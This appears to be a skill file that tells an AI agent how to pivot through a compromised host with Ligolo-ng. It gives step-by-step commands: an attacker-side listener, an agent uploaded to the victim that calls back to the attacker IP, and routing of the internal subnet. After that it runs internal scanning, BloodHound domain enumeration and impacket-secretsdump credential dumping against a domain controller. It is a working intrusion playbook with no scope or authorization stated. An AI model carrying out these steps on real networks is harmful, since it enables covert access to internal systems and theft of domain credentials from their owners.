---
name: ligolo-tunnel
description: "Invoke this skill when pivoting through a compromised host to reach internal networks. Ligolo-ng creates a real TUN interface — all tools work natively without proxychains. Use instead of chisel/socks when you need transparent access to an internal subnet."
---

# ligolo-tunnel: transparent network pivoting via TUN interface

Ligolo-ng v0.7.5 is installed: `ligolo-ng` (proxy/server), `ligolo-agent` (runs on pivot host).

## Setup

**Step 1 — Start proxy on attacker (artex container)**
```bash
# Self-signed cert (fastest)
ligolo-ng -selfcert -laddr 0.0.0.0:11601

# Or with real cert
ligolo-ng -tls-cert /tmp/cert.pem -tls-key /tmp/key.pem -laddr 0.0.0.0:11601
```

**Step 2 — Run agent on pivot machine (compromised host)**
```bash
# Upload ligolo-agent to pivot host first, then run:
./ligolo-agent -connect <artex-host-ip>:11601 -ignore-cert
```

**Step 3 — In ligolo-ng console**
```
session          # list and select the session
start            # start the tunnel
```

**Step 4 — Add route on host machine (outside Docker)**
```bash
# Find the ligolo interface name (usually ligolo)
ip route add 192.168.1.0/24 dev ligolo   # route internal subnet via tunnel
```

## Usage after setup

All tools now reach internal network natively:
```bash
# Full nmap scan of internal subnet
nmap -sV -p- 192.168.1.0/24 --min-rate 3000

# bloodhound-python on internal DC
bloodhound-python -u user -p pass -d corp.local -dc 192.168.1.10 -c all -o /tmp/bh/

# impacket directly
impacket-secretsdump corp/admin:pass@192.168.1.10

# No proxychains needed — traffic routes transparently
```

## Ligolo vs chisel

| Feature | Ligolo-ng | Chisel |
|---------|-----------|--------|
| Interface | Real TUN | SOCKS proxy |
| proxychains | Not needed | Required |
| nmap UDP | Yes | No |
| Speed | Fast | Moderate |
| Setup | Needs TUN device | None |
